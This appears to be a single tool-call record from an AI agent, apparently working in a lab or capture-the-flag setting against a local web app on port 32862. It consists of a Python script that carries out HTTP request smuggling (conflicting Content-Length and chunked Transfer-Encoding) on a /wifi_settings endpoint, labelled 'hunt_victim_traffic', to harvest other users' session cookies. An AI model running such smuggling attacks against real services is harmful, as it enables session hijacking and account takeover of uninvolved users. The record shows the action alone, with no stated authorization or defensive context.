# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.6)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# search for victim traffic: repeat capture of Set-Cookie values without our cookie\nfound=set()\nfor i in range(6):\n    inner='GET /wifi_settings?debug=session HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nConnection: keep-alive\\r\\n\\r\\n'\n    follow='GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n'\n    buf=smug(inner,follow)\n    for m in re.finditer(rb'Set-Cookie: session=([^;\\r\\n]+)', buf):\n        v=m.group(1).decode()\n        if v!=COOKIE:\n            print('DIFFERENT COOKIE at iter',i,v)\n            found.add(v)\n    time.sleep(1)\nprint('done, distinct foreign cookies:', found)\nEOF"},"identifier":"hunt_victim_traffic"}
```

